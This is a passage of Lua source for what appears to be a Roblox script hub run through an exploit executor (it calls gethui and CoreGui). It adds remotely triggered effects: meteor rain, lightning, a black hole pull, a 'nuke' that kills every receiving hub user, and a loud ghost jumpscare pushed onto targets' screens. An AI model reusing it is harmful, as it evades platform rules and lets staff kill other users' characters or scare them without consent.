		local prev = topPos
		for i = 1, segs do
			local p
			if i == segs then
				p = hitPos
			else
				p = topPos:Lerp(hitPos, i / segs) + Vector3.new(math.random(-7, 7), 0, math.random(-7, 7))
			end
			local len = (p - prev).Magnitude
			if len > 0.05 then
				local seg = newPart({
					Size = Vector3.new(width, width, len),
					CFrame = CFrame.lookAt((prev + p) / 2, p),
					Color = Color3.fromRGB(190, 220, 255),
				})
				fadeOut(seg, 0.55)
			end
			prev = p
		end
	end

	-- Thunder strike: sky goes dark, lightning hits you, you die (if `kill`)
	local function thunderStrike(kill, sec)
		local hrp = root()
		if not hrp then return end
		-- everything goes dark
		blackoutOn()
		later("blackout", sec, blackoutOff)
		playSound("bass", { Volume = 0.8, Pitch = 0.3, Time = 2 })

		task.delay(1.3, function()
			local h = root()
			if not h then return end
			local flash = Instance.new("ColorCorrectionEffect")
			flash.Brightness = 1
			flash.Parent = Lighting
			tween(flash, 0.7, { Brightness = 0 })
			Debris:AddItem(flash, 0.9)

			local hit = h.Position - Vector3.new(0, 2.5, 0)
			for i = 1, 3 do
				task.delay((i - 1) * 0.12, function()
					lightningBolt(hit + Vector3.new(math.random(-6, 6), 160, math.random(-6, 6)), hit, i == 1 and 1.4 or 0.6)
				end)
			end
			playSound("boom", { Volume = 1, Pitch = 0.8 })
			playSound("boom", { Volume = 0.8, Pitch = 1.3 })

			local scorch = newPart({
				Shape = Enum.PartType.Cylinder,
				Size = Vector3.new(0.2, 9, 9),
				CFrame = CFrame.new(hit) * CFrame.Angles(0, 0, math.rad(90)),
				Color = Color3.fromRGB(255, 255, 255),
				Transparency = 0.2,
			})
			fadeOut(scorch, 1.2)

			if kill then
				task.delay(0.15, function()
					local hum = lp.Character and lp.Character:FindFirstChildOfClass("Humanoid")
					if hum then
						hum.Health = 0
					end
				end)
			end
		end)
	end


	-- MEGA EFFECTS: huge range (hundreds of studs around you). Duration = My Effect Time (10-100 s). ----
	local function groundBelow(pos)
		local rp = RaycastParams.new()
		rp.FilterType = Enum.RaycastFilterType.Exclude
		rp.FilterDescendantsInstances = { lp.Character or fxFolder, fxFolder }
		local hit = workspace:Raycast(pos + Vector3.new(0, 400, 0), Vector3.new(0, -900, 0), rp)
		return hit and hit.Position or pos
	end

	-- Camera shake: getAmp(elapsed) returns the strength every frame (0 = none). Returns a stop function.
	local shakeId = 0
	local shakeActive = 0
	local function startShake(getAmp, dur)
		shakeId += 1
		shakeActive += 1
		local name = "VXShake" .. shakeId
		local t0 = os.clock()
		local bound = true
		local function stop()
			if bound then
				bound = false
				shakeActive -= 1
				pcall(function() RunService:UnbindFromRenderStep(name) end)
				if shakeActive <= 0 then
					shakeActive = 0
					pcall(function()
						local h = lp.Character and lp.Character:FindFirstChildOfClass("Humanoid")
						if h then h.CameraOffset = Vector3.zero end
					end)
				end
			end
		end
		RunService:BindToRenderStep(name, Enum.RenderPriority.Camera.Value + 1, function()
			local el = os.clock() - t0
			local cam = workspace.CurrentCamera
			if el >= dur or not cam then return stop() end
			local a = getAmp(el)
			if a > 0 then
				local rx, ry = math.random() - 0.5, math.random() - 0.5
				cam.CFrame = cam.CFrame
					* CFrame.new(rx * a, ry * a, 0)
					* CFrame.Angles(math.rad(ry * a * 1.6), math.rad(rx * a * 1.6), math.rad((math.random() - 0.5) * a * 0.9))
				pcall(function()
					local h = lp.Character and lp.Character:FindFirstChildOfClass("Humanoid")
					if h then h.CameraOffset = Vector3.new(rx * a * 0.35, ry * a * 0.35, 0) end
				end)
			end
		end)
		task.delay(dur + 0.2, stop)
		return stop
	end

	-- Screen tint (e.g. light red). Lives in ambienceObjs so "Stop Effects" removes it too.
	local function tintScreen(color, dur, saturation)
		local cc = Instance.new("ColorCorrectionEffect")
		cc.Name = "VXTint"
		cc.TintColor = Color3.new(1, 1, 1)
		cc.Parent = Lighting
		table.insert(ambienceObjs, cc)
		tween(cc, 1.2, { TintColor = color, Saturation = saturation or 0 })
		task.delay(math.max(dur - 1.2, 0.5), function()
			if cc.Parent then
				tween(cc, 1.2, { TintColor = Color3.new(1, 1, 1), Saturation = 0 })
				Debris:AddItem(cc, 1.4)
			end
		end)
		return cc
	end

	local function screenFlash(strength, fade)
		local flash = Instance.new("ColorCorrectionEffect")
		flash.Brightness = strength
		flash.Parent = Lighting
		tween(flash, fade, { Brightness = 0 })
		Debris:AddItem(flash, fade + 0.2)
	end

	-- Light-red full-screen glow (a GUI overlay, so it shows even when the game ignores Lighting effects)
	local function fxScreenGui(name, order)
		local gui = Instance.new("ScreenGui")
		gui.Name = name
		gui.IgnoreGuiInset = true
		gui.ResetOnSpawn = false
		gui.DisplayOrder = order or 40
		local ok = pcall(function()
			gui.Parent = (gethui and gethui()) or game:GetService("CoreGui")
		end)
		if not ok or not gui.Parent then
			gui.Parent = lp:WaitForChild("PlayerGui")
		end
		return gui
	end

	local function redOverlay(dur)
		local gui = fxScreenGui("VXRedScreen", 40)
		local f = Instance.new("Frame")
		f.Size = UDim2.fromScale(1, 1)
		f.BackgroundColor3 = Color3.fromRGB(255, 45, 45)
		f.BackgroundTransparency = 1
		f.BorderSizePixel = 0
		f.Active = false
		f.Parent = gui
		table.insert(ambienceObjs, gui)
		tween(f, 1.2, { BackgroundTransparency = 0.8 })
		local t0, gen, conn = os.clock(), fxGen, nil
		conn = RunService.Heartbeat:Connect(function()
			local el = os.clock() - t0
			if not gui.Parent or gen ~= fxGen or el >= dur then
				conn:Disconnect()
				if gui.Parent then
					tween(f, 1.2, { BackgroundTransparency = 1 })
					Debris:AddItem(gui, 1.4)
				end
				return
			end
			if el > 1.3 then
				f.BackgroundTransparency = 0.8 + math.sin(el * 2.2) * 0.05
			end
		end)
	end

	-- 1) METEOR RAIN: burning meteors fall over a radius of ~500 studs
	local function meteorRain(d)
		local hrp = root()
		if not hrp then return notify("Meteor Rain", "Character not found", "Error") end
		local dur = math.clamp(tonumber(d) or effectSeconds, 10, 100)
		local center = hrp.Position
		local token = beginAmbience({
			Brightness = 1, ClockTime = 18.5, Ambient = Color3.fromRGB(120, 50, 20),
			OutdoorAmbient = Color3.fromRGB(150, 60, 20), FogColor = Color3.fromRGB(110, 40, 15),
			FogStart = 100, FogEnd = 1400,
		}, 1)
		tintScreen(Color3.fromRGB(255, 120, 120), dur, -0.1) -- light red screen
		redOverlay(dur)
		playSound("boom", { Volume = 2.5, Pitch = 0.5 })
		playSound("bass", { Volume = 1.5, Pitch = 0.4, Loop = true, Time = dur })
		playSound("whoosh", { Volume = 1.2, Pitch = 0.5, Loop = true, Time = dur })
		startShake(function(el) return 0.12 end, dur) -- faint rumble
		notify("Meteor Rain", "Meteors incoming for " .. dur .. "s", "Warning")
		local acc, alive = 0, 0
		runFx(dur, function(t, dt)
			acc += dt
			while acc > 0.07 do
				acc -= 0.07
				if alive >= 120 then break end
				alive += 1
				local r = 30 + math.random() * 470
				local ang = math.random() * math.pi * 2
				local ground = groundBelow(Vector3.new(center.X + math.cos(ang) * r, center.Y, center.Z + math.sin(ang) * r))
				local size = math.random(4, 14)
				local startPos = ground + Vector3.new(math.random(-120, 120), 420 + math.random(0, 150), math.random(-120, 120))
				local rock = newPart({
					Shape = Enum.PartType.Ball, Size = Vector3.new(size, size, size),
					Color = Color3.fromRGB(255, 120 + math.random(0, 80), 20), Position = startPos,
				})
				local trail = Instance.new("ParticleEmitter")
				trail.Texture = "rbxasset://textures/particles/smoke_main.dds"
				trail.Color = ColorSequence.new(Color3.fromRGB(255, 140, 40), Color3.fromRGB(60, 40, 30))
				trail.Size = NumberSequence.new(size * 0.9, size * 0.3)
				trail.Transparency = NumberSequence.new(0.2, 1)
				trail.Lifetime = NumberRange.new(0.6, 1.2)
				trail.Speed = NumberRange.new(0, 3)
				trail.Rate = 40
				trail.Parent = rock
				local fall = 1.6 + math.random() * 1.0
				tween(rock, fall, { Position = ground }, Enum.EasingStyle.Linear)
				task.delay(fall, function()
					alive -= 1
					rock:Destroy()
					local ring = newPart({
						Shape = Enum.PartType.Cylinder, Size = Vector3.new(0.5, 4, 4),
						CFrame = CFrame.new(ground + Vector3.new(0, 0.5, 0)) * CFrame.Angles(0, 0, math.rad(90)),
						Color = Color3.fromRGB(255, 160, 50), Transparency = 0.2,
					})
					tween(ring, 0.8, { Size = Vector3.new(0.5, size * 9, size * 9), Transparency = 1 })
					Debris:AddItem(ring, 0.9)
					local blast = newPart({
						Shape = Enum.PartType.Ball, Size = Vector3.new(size, size, size),
						Position = ground + Vector3.new(0, size / 3, 0), Color = Color3.fromRGB(255, 230, 150), Transparency = 0.1,
					})
					tween(blast, 0.6, { Size = Vector3.new(size * 4, size * 4, size * 4), Transparency = 1 })
					Debris:AddItem(blast, 0.7)
					if math.random() < 0.3 then
						playSound("boom", { Volume = 2.5, Pitch = 0.7 + math.random() * 0.6 })
					end
				end)
			end
		end)
		endAmbienceAfter(token, dur)
	end

	-- 2) SHOCKWAVE: huge pulses that expand ~700 studs in every direction
	local function megaShockwave(d)
		local hrp = root()
		if not hrp then return notify("Shockwave", "Character not found", "Error") end
		local dur = math.clamp(tonumber(d) or effectSeconds, 10, 100)
		local center = hrp.Position - Vector3.new(0, 2.5, 0)
		local pulses = math.max(3, math.floor(dur / 2.5))
		local gen = fxGen
		notify("Shockwave", pulses .. " pulses", "Warning")
		startShake(function(el) return 0.6 end, dur) -- constant rumble between pulses
		for i = 1, pulses do
			task.delay((i - 1) * (dur / pulses), function()
				if gen ~= fxGen then return end
				local ring = newPart({
					Shape = Enum.PartType.Cylinder, Size = Vector3.new(1.5, 4, 4),
					CFrame = CFrame.new(center) * CFrame.Angles(0, 0, math.rad(90)),
					Color = Color3.fromRGB(120, 200, 255), Transparency = 0.1,
				})
				tween(ring, 2.4, { Size = Vector3.new(6, 1400, 1400), Transparency = 1 })
				Debris:AddItem(ring, 2.6)
				local column = newPart({
					Shape = Enum.PartType.Cylinder, Size = Vector3.new(120, 4, 4),
					CFrame = CFrame.new(center + Vector3.new(0, 55, 0)) * CFrame.Angles(0, 0, math.rad(90)),
					Color = Color3.fromRGB(200, 235, 255), Transparency = 0.5,
				})
				tween(column, 2.0, { Size = Vector3.new(240, 900, 900), Transparency = 1 })
				Debris:AddItem(column, 2.2)
				playSound("boom", { Volume = 4, Pitch = 0.55 + (i % 3) * 0.15 })
				playSound("bass", { Volume = 3, Pitch = 0.3, Time = 2 })
				playSound("whoosh", { Volume = 2, Pitch = 0.5 })
				screenFlash(0.6, 0.9)
				startShake(function(el) return 7 * math.max(0, 1 - el / 2.2) ^ 1.3 end, 2.2) -- hard shake that fades out
			end)
		end
	end

	-- 3) LIGHTNING STORM: dark sky, bolts striking all around (radius ~450)
	local function lightningStorm(d)
		local hrp = root()
		if not hrp then return notify("Lightning Storm", "Character not found", "Error") end
		local dur = math.clamp(tonumber(d) or effectSeconds, 10, 100)
		local center = hrp.Position
		local token = beginAmbience({
			Brightness = 0.2, ClockTime = 0, Ambient = Color3.fromRGB(25, 30, 50),
			OutdoorAmbient = Color3.fromRGB(25, 30, 55), FogColor = Color3.fromRGB(20, 25, 40),
			FogStart = 0, FogEnd = 900,
		}, 1)
		playSound("bass", { Volume = 2.5, Pitch = 0.35, Loop = true, Time = dur })
		playSound("whoosh", { Volume = 3, Pitch = 0.45, Loop = true, Time = dur }) -- wind
		playSound("boom", { Volume = 6, Pitch = 0.55 })
		notify("Lightning Storm", "Storm for " .. dur .. "s", "Warning")
		local acc = 0
		runFx(dur, function(t, dt)
			acc += dt
			if acc > 0.18 then
				acc = 0
				for _ = 1, 2 do
					local r = math.random(20, 450)
					local ang = math.random() * math.pi * 2
					local ground = groundBelow(Vector3.new(center.X + math.cos(ang) * r, center.Y, center.Z + math.sin(ang) * r))
					lightningBolt(ground + Vector3.new(math.random(-30, 30), 280, math.random(-30, 30)), ground, math.random(8, 22) / 10)
					if math.random() < 0.6 then
						playSound("boom", { Volume = 6 + math.random() * 2, Pitch = 0.55 + math.random() * 0.5 })
						task.delay(math.random() * 0.5, function() playSound("bass", { Volume = 3, Pitch = 0.3 + math.random() * 0.2, Time = 2 }) end)
					end
				end
				if math.random() < 0.3 then
					screenFlash(0.45, 0.5)
					playSound("boom", { Volume = 8, Pitch = 0.9 })
					startShake(function(el) return 3 * (1 - el / 0.6) end, 0.6)
				end
			end
		end)
		endAmbienceAfter(token, dur)
	end

	-- 4) BLACK HOLE: everyone is pulled in (gently at first, then harder), stretched like spaghetti,
	--    dragged through the horizon at the end, then spat back out where they started.
	local function blackHoleCenter()
		local hrp = root()
		if not hrp then return nil end
		local cf = hrp.CFrame
		local fwd = Vector3.new(cf.LookVector.X, 0, cf.LookVector.Z)
		fwd = fwd.Magnitude > 0.1 and fwd.Unit or Vector3.new(0, 0, -1)
		return cf.Position + fwd * 240 + Vector3.new(0, 70, 0)
	end
	Library.GetBlackHoleCenter = blackHoleCenter

	local function blackHole(d, info)
		local hrp = root()
		if not hrp then return notify("Black Hole", "Character not found", "Error") end
		local dur = math.clamp(tonumber(d) or effectSeconds, 10, 100)
		local startCF = hrp.CFrame
		local center = blackHoleCenter()
		if type(info) == "table" and tonumber(info.hx) and tonumber(info.hy) and tonumber(info.hz) then
			local shared = Vector3.new(info.hx, info.hy, info.hz)
			if (shared - startCF.Position).Magnitude < 1500 then
				center = shared -- one shared hole for everybody near the sender
			end
		end
		local CORE = 90 -- core diameter
		local HORIZON = 62 -- you are held at this distance until the final plunge
		local PLUNGE = 1.8 -- last seconds: you fall through the horizon
		local token = beginAmbience({
			Brightness = 0.5, ClockTime = 0, Ambient = Color3.fromRGB(10, 0, 25),
			OutdoorAmbient = Color3.fromRGB(15, 0, 30), FogColor = Color3.fromRGB(8, 0, 18),
			FogStart = 0, FogEnd = 1500,
		}, 1.2)
		local cc = Instance.new("ColorCorrectionEffect")
		cc.Name = "VXHoleCC"
		cc.Parent = Lighting
		table.insert(ambienceObjs, cc)
		playSound("boom", { Volume = 5, Pitch = 0.35 })
		playSound("bass", { Volume = 4, Pitch = 0.25, Loop = true, Time = dur })
		local windSnd = playSound("whoosh", { Volume = 1, Pitch = 0.3, Loop = true, Time = dur })
		notify("Black Hole", "Opened for " .. dur .. "s - you are being pulled in", "Warning")

		local core = newPart({
			Shape = Enum.PartType.Ball, Size = Vector3.new(1, 1, 1), Position = center,
			Color = Color3.new(0, 0, 0), Material = Enum.Material.SmoothPlastic,
		})
		tween(core, 2.5, { Size = Vector3.new(CORE, CORE, CORE) })
		local glow = newPart({
			Shape = Enum.PartType.Ball, Size = Vector3.new(1, 1, 1), Position = center,
			Color = Color3.fromRGB(150, 60, 255), Transparency = 0.7,
		})
		tween(glow, 2.5, { Size = Vector3.new(CORE * 1.5, CORE * 1.5, CORE * 1.5) })
		local light = Instance.new("PointLight")
		light.Color = Color3.fromRGB(255, 150, 60)
		light.Range = 60
		light.Brightness = 3
		light.Parent = glow
		local photon = newPart({ -- thin bright ring right at the edge (light bending around the hole)
			Shape = Enum.PartType.Cylinder, Size = Vector3.new(0.6, 1, 1),
			CFrame = CFrame.new(center) * CFrame.Angles(0, 0, math.rad(90)),
			Color = Color3.fromRGB(255, 235, 200), Transparency = 0.25,
		})
		tween(photon, 2.5, { Size = Vector3.new(0.6, CORE * 1.18, CORE * 1.18) })

		local tilt = CFrame.Angles(math.rad(25), 0, math.rad(10))
		local discs = {}
		for i = 1, 5 do
			local size = 290 - i * 40
			local disc = newPart({
				Shape = Enum.PartType.Cylinder, Size = Vector3.new(1.2, 1, 1),
				CFrame = CFrame.new(center) * tilt * CFrame.Angles(0, 0, math.rad(90)),
				Color = (i % 2 == 0) and Color3.fromRGB(255, 140, 40) or Color3.fromRGB(170, 70, 255),
				Transparency = 0.35,
			})
			tween(disc, 2.5, { Size = Vector3.new(1.2, size, size) })
			table.insert(discs, disc)
		end

		-- debris spirals INTO the hole (faster and stretched the closer it gets), then respawns far away
		local bits = {}
		for i = 1, 110 do
			local s2 = math.random(2, 6)
			table.insert(bits, {
				part = newPart({
					Size = Vector3.new(s2, s2, s2), Color = Color3.fromRGB(200, 150 + math.random(0, 80), 255),
					Material = Enum.Material.Neon,
				}),
				r = 80 + math.random() * 260, a = math.random() * math.pi * 2, h = math.random(-10, 10), size = s2,
			})
		end

		-- pull: YOUR character on YOUR screen; released and put back at the start spot at the end
		local hum0 = hrp.Parent and hrp.Parent:FindFirstChildOfClass("Humanoid")
		local origFov = workspace.CurrentCamera and workspace.CurrentCamera.FieldOfView or 70
		-- spaghettification: R15 body scale values get stretched tall and thin (restored at the end)
		local scales = {}
		if hum0 then
			for _, nm in ipairs({ "BodyHeightScale", "BodyWidthScale", "BodyDepthScale" }) do
				local v = hum0:FindFirstChild(nm)
				if v and v:IsA("NumberValue") then
					scales[nm] = { v, v.Value }
				end
			end
		end
		local closeness = 0 -- 0 far .. 1 at the horizon (drives shake, fov, color, sound)
		local nextBeat = 0
		local stopShake = startShake(function(el)
			return math.clamp(el / 3, 0, 1) * (0.2 + 3.2 * closeness * closeness)
		end, dur)

		runFx(dur, function(t, dt)
			local rampTime = math.clamp(dur * 0.3, 4, 10)
			local ramp = math.clamp(t / rampTime, 0, 1)
			ramp = ramp * ramp * (3 - 2 * ramp) -- smooth start
			local plunging = t > dur - PLUNGE
			local pulse = 1 + math.sin(t * 3) * 0.03
			if t > 2.5 then core.Size = Vector3.new(CORE, CORE, CORE) * pulse end

			-- debris
			for _, b in ipairs(bits) do
				b.r -= (6 + 2400 / b.r) * dt
				if b.r < CORE / 2 + 4 then
					b.r = 250 + math.random() * 110
					b.a = math.random() * math.pi * 2
				end
				b.a += (3500 / (b.r ^ 1.5)) * dt
				local pos = center + (tilt * CFrame.new(math.cos(b.a) * b.r, b.h * (b.r / 200), math.sin(b.a) * b.r)).Position
				local tangent = (tilt * CFrame.new(-math.sin(b.a), 0, math.cos(b.a))).Position
				local stretch = 1 + math.clamp((160 - b.r) / 28, 0, 5)
				b.part.Size = Vector3.new(b.size, b.size, b.size * stretch)
				b.part.CFrame = CFrame.lookAt(pos, pos + tangent)
			end

			-- gravity on the local character
			local h = root()
			if not h then return end
			local to = center - h.Position
			local dist = to.Magnitude
			local dir = dist > 0.01 and to.Unit or Vector3.new(0, 1, 0)
			closeness = math.clamp(1 - (dist - HORIZON) / 520, 0, 1)
			if hum0 and hum0.Parent and not hum0.PlatformStand then
				hum0.PlatformStand = true -- you cannot walk against it
			end
			local vel = h.AssemblyLinearVelocity
			if dist > HORIZON or plunging then
				local accel = math.clamp(1.1e7 / math.max(dist * dist, 900), 45, 1100) * ramp
				if plunging then accel = accel * 2.2 end
				vel = vel * (1 - math.min(dt * 0.9, 0.5)) + dir * accel * dt
				vel += Vector3.new(0, workspace.Gravity * dt * 0.85 * ramp, 0) -- you float instead of dropping
				local cap = 40 + 240 * ramp
				if vel.Magnitude > cap then vel = vel.Unit * cap end
			else
				-- at the horizon: stop falling in, drift around it
				local tangential = dir:Cross(Vector3.new(0, 1, 0))
				vel = vel * 0.88 + tangential * 7
			end
			h.AssemblyLinearVelocity = vel
			h.AssemblyAngularVelocity = Vector3.new(math.sin(t * 2) * 5, 3, math.cos(t * 2.3) * 5) * closeness

			-- spaghettification
			local st = plunging and 1 or closeness * closeness
			for nm, e in pairs(scales) do
				if e[1].Parent then
					e[1].Value = nm == "BodyHeightScale" and e[2] * (1 + 1.8 * st) or e[2] * (1 - 0.6 * st)
				end
			end

			-- feel: wider field of view, darker, colours drain, deep heartbeat that speeds up
			local cam = workspace.CurrentCamera
			if cam then cam.FieldOfView = origFov + 30 * closeness * ramp end
			cc.Saturation = -0.7 * closeness
			cc.Brightness = -0.25 * closeness
			cc.Contrast = 0.25 * closeness
			if plunging then
				local p = math.clamp((t - (dur - PLUNGE)) / PLUNGE, 0, 1)
				cc.Brightness = -0.25 - 0.75 * p
			end
			if windSnd then
				windSnd.Volume = math.min(10, (1 + 6 * closeness) * soundVolume * VOL_BOOST)
				windSnd.PlaybackSpeed = 0.3 + 0.9 * closeness
			end
			if t > nextBeat then
				nextBeat = t + math.max(0.45, 1.6 - 1.1 * closeness)
				playSound("bass", { Volume = 2 + 3 * closeness, Pitch = 0.22 + 0.12 * closeness, Time = 1.5 })
			end
		end, function()
			stopShake()
			for _, e in pairs(scales) do
				if e[1].Parent then e[1].Value = e[2] end
			end
			local cam = workspace.CurrentCamera
			if cam then tween(cam, 0.8, { FieldOfView = origFov }) end
			fadeOut(core, 1.5)
			fadeOut(glow, 1.5)
			fadeOut(photon, 1.5)
			for _, disc in ipairs(discs) do fadeOut(disc, 1.5) end
			for _, b in ipairs(bits) do fadeOut(b.part, 1.5) end
			-- spit you back out where you started (safe: no fall from the sky)
			local h = root()
			if h then
				h.AssemblyLinearVelocity = Vector3.zero
				h.AssemblyAngularVelocity = Vector3.zero
				h.CFrame = startCF
			end
			if hum0 and hum0.Parent then hum0.PlatformStand = false end
			screenFlash(1, 1.2)
			playSound("boom", { Volume = 6, Pitch = 0.7 })
			if windSnd then windSnd:Stop() end
		end)
		endAmbienceAfter(token, dur)
	end


	-- ==============================================================================================
	-- NUKE (all servers): Titan-style rumbling + giant footsteps, then a huge blast that kills every
	-- hub user who receives it. The sender dies too while Library.NukeKillsSender is true.
	-- ==============================================================================================
	local NUKE_RUMBLE = 7 -- seconds of rumbling before the blast
	Library.NukeKillsSender = true -- true: the staff member who fires the nuke dies too; false: only watches
	local function nukeBlast(d)
		d = d or {}
		local gen = fxGen
		beginAmbience({
			Brightness = 0.7, ClockTime = 17, Ambient = Color3.fromRGB(75, 42, 30),
			OutdoorAmbient = Color3.fromRGB(95, 52, 36), FogColor = Color3.fromRGB(115, 72, 50),
			FogStart = 0, FogEnd = 520,
		}, 2.5)
		pcall(function()
			Loader:Notify({ Title = "NUKE", Content = "Nuclear strike incoming...", Type = "Error", Duration = 6, Force = true })
		end)

		-- rumbling that keeps getting stronger
		startShake(function(el) return 0.6 + 3.2 * (el / NUKE_RUMBLE) ^ 1.5 end, NUKE_RUMBLE)
		playSound("bass", { Volume = 4, Pitch = 0.18, Loop = true, Time = NUKE_RUMBLE })
		playSound("whoosh", { Volume = 2, Pitch = 0.3, Loop = true, Time = NUKE_RUMBLE })

		-- giant footsteps: the gap between steps gets shorter and shorter
		local at, gap = 0.4, 1.5
		while at < NUKE_RUMBLE - 0.3 do
			local when = at
			task.delay(when, function()
				if gen ~= fxGen then return end
				local k = when / NUKE_RUMBLE
				playSound("boom", { Volume = 3 + 4 * k, Pitch = 0.2 + 0.08 * (math.random())})
				playSound("bass", { Volume = 3, Pitch = 0.15, Time = 1.5 })
				startShake(function(el) return (3 + 4 * k) * math.max(0, 1 - el / 0.7) ^ 1.5 end, 0.7)
			end)
			at += gap
			gap = math.max(0.45, gap * 0.82)
		end

		-- THE BLAST
		task.delay(NUKE_RUMBLE, function()
			if gen ~= fxGen then return end
			screenFlash(6, 4)
			playSound("boom", { Volume = 10, Pitch = 0.35 })
			playSound("boom", { Volume = 10, Pitch = 0.5 })
			playSound("boom", { Volume = 9, Pitch = 0.7 })
			playSound("bass", { Volume = 10, Pitch = 0.15, Time = 5 })
			playSound("whoosh", { Volume = 8, Pitch = 0.3, Time = 4 })
			startShake(function(el) return 16 * math.max(0, 1 - el / 6) ^ 1.2 end, 6)

			local token = beginAmbience({
				Brightness = 3, ClockTime = 14, Ambient = Color3.fromRGB(255, 150, 70),
				OutdoorAmbient = Color3.fromRGB(255, 140, 60), FogColor = Color3.fromRGB(255, 120, 40),
				FogStart = 0, FogEnd = 350,
			}, 0.15)
			endAmbienceAfter(token, 9)

			local h = root()
			if h then
				local pos = h.Position - Vector3.new(0, 2.5, 0)
				local function ball(size0, size1, color, t, offset0, offset1, trans1)
					local b = newPart({
						Shape = Enum.PartType.Ball, Size = size0, CFrame = CFrame.new(pos + offset0),
						Color = color, Transparency = 0.05,
					})
					tween(b, t, { Size = size1, CFrame = CFrame.new(pos + offset1), Transparency = trans1 or 1 })
					Debris:AddItem(b, t + 0.3)
					return b
				end
				-- fireball + white core
				ball(Vector3.new(6, 6, 6), Vector3.new(900, 900, 900), Color3.fromRGB(255, 130, 25), 3, Vector3.zero, Vector3.new(0, 120, 0), 0.8)
				ball(Vector3.new(4, 4, 4), Vector3.new(520, 520, 520), Color3.fromRGB(255, 255, 255), 1.8, Vector3.zero, Vector3.new(0, 60, 0), 1)
				-- mushroom cloud: cap rises on a stem
				ball(Vector3.new(20, 20, 20), Vector3.new(460, 280, 460), Color3.fromRGB(255, 95, 20), 4.5, Vector3.new(0, 60, 0), Vector3.new(0, 760, 0), 0.85)
				local stem = newPart({
					Shape = Enum.PartType.Cylinder, Size = Vector3.new(60, 10, 10),
					CFrame = CFrame.new(pos + Vector3.new(0, 30, 0)) * CFrame.Angles(0, 0, math.rad(90)),
					Color = Color3.fromRGB(230, 90, 25), Transparency = 0.1,
				})
				tween(stem, 4.5, {
					Size = Vector3.new(720, 110, 110),
					CFrame = CFrame.new(pos + Vector3.new(0, 380, 0)) * CFrame.Angles(0, 0, math.rad(90)),
					Transparency = 0.9,
				})
				Debris:AddItem(stem, 4.8)
				-- ground shockwave rings
				for i = 1, 3 do
					task.delay((i - 1) * 0.35, function()
						local ring = newPart({
							Shape = Enum.PartType.Cylinder, Size = Vector3.new(8, 4, 4),
							CFrame = CFrame.new(pos) * CFrame.Angles(0, 0, math.rad(90)),
							Color = i == 1 and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(255, 170, 70),
							Transparency = 0.1,
						})
						tween(ring, 3.5, { Size = Vector3.new(10, 2600, 2600), Transparency = 1 })
						Debris:AddItem(ring, 3.7)
					end)
				end
			end

			-- everyone who receives it dies (the sender survives)
			if not d.noKill then
				task.delay(0.4, function()
					local c = lp.Character
					local hum = c and c:FindFirstChildOfClass("Humanoid")
					if hum then
						pcall(function() hum.Health = 0 end)
						pcall(function() c:BreakJoints() end)
					end
				end)
			end
		end)
	end

	-- ==============================================================================================
	-- SCARE: a ghost face slams onto the target's screen with a loud screech, then flies away.
	-- (Drawn with UI frames, no asset needed. Put an "rbxassetid://ID" in SCARE_SOUND for a real scream.)
	-- ==============================================================================================
	local SCARE_SOUND = ""
	local function scareGhost(d)
		local gen = fxGen
		local gui = fxScreenGui("VXScare", 998)
		local black = Instance.new("Frame")
		black.Size = UDim2.fromScale(1, 1)
		black.BackgroundColor3 = Color3.new(0, 0, 0)
		black.BackgroundTransparency = 0.15
		black.BorderSizePixel = 0
		black.Parent = gui

		local ghost = Instance.new("Frame")
		ghost.AnchorPoint = Vector2.new(0.5, 0.5)
		ghost.Position = UDim2.fromScale(0.5, 0.5)
		ghost.Size = UDim2.fromScale(0.06, 0.1)
		ghost.BackgroundTransparency = 1
		ghost.Visible = false
		ghost.Parent = gui

		local function box(parent, px, py, sx, sy, color, round)
			local f = Instance.new("Frame")
			f.Position = UDim2.fromScale(px, py)
			f.Size = UDim2.fromScale(sx, sy)
			f.BackgroundColor3 = color
			f.BorderSizePixel = 0
			f.Parent = parent
			local cr = Instance.new("UICorner")
			cr.CornerRadius = UDim.new(round, 0)
			cr.Parent = f
			return f
		end
		local WHITE, BLACKC, RED = Color3.fromRGB(235, 240, 250), Color3.new(0, 0, 0), Color3.fromRGB(255, 0, 0)
		local body = box(ghost, 0, 0, 1, 1, WHITE, 0.42)
		box(body, 0.14, 0.24, 0.26, 0.24, BLACKC, 0.5) -- left eye
		box(body, 0.60, 0.24, 0.26, 0.24, BLACKC, 0.5) -- right eye
		box(body, 0.23, 0.33, 0.08, 0.08, RED, 0.5) -- red pupils
		box(body, 0.69, 0.33, 0.08, 0.08, RED, 0.5)
		box(body, 0.32, 0.56, 0.36, 0.34, BLACKC, 0.5) -- screaming mouth

		local function cleanup()
			if gui.Parent then gui:Destroy() end
		end

		task.spawn(function()
			-- 1) a short dark, silent moment
			playSound("bass", { Volume = 2, Pitch = 0.2, Time = 1 })
			task.wait(0.8)
			if gen ~= fxGen then return cleanup() end
			-- 2) the ghost slams in with a screech
			ghost.Visible = true
			black.BackgroundTransparency = 0
			if SCARE_SOUND ~= "" then playSound(SCARE_SOUND, { Volume = 10 }) end
			playSound("whoosh", { Volume = 8, Pitch = 2.4, Time = 2 })
			playSound("ping", { Volume = 10, Pitch = 0.4, Time = 2 })
			playSound("boom", { Volume = 8, Pitch = 0.5 })
			playSound("shot", { Volume = 6, Pitch = 0.6 })
			tween(ghost, 0.12, { Size = UDim2.fromScale(1.15, 1.45) }, Enum.EasingStyle.Quart)
			startShake(function(el) return 3.5 * math.max(0, 1 - el / 1.4) end, 1.4)
			-- 3) jitter + red flicker while it stares
			local t0 = os.clock()
			while os.clock() - t0 < 1.3 and gen == fxGen do
				local j = 0.012
				ghost.Position = UDim2.fromScale(0.5 + (math.random() - 0.5) * j * 2, 0.5 + (math.random() - 0.5) * j * 2)
				black.BackgroundColor3 = math.random() < 0.35 and Color3.fromRGB(120, 0, 0) or Color3.new(0, 0, 0)
				task.wait(0.04)
			end
			-- 4) it flies away
			tween(ghost, 0.4, { Position = UDim2.fromScale(0.5, -1.2), Size = UDim2.fromScale(0.3, 0.4) }, Enum.EasingStyle.Back, Enum.EasingDirection.In)
			tween(black, 0.5, { BackgroundTransparency = 1 })
			task.wait(0.6)
			cleanup()
		end)
		Debris:AddItem(gui, 6)
	end

	-- Disaster effects are loaded in their own protected chunk: if anything in them is broken,
	-- the hub, floating button and admin panel still load (the error is printed in the console / log).
	do
		local okFx, errFx = pcall(function()
			local DISASTER_SRC = [==[
local H = ...
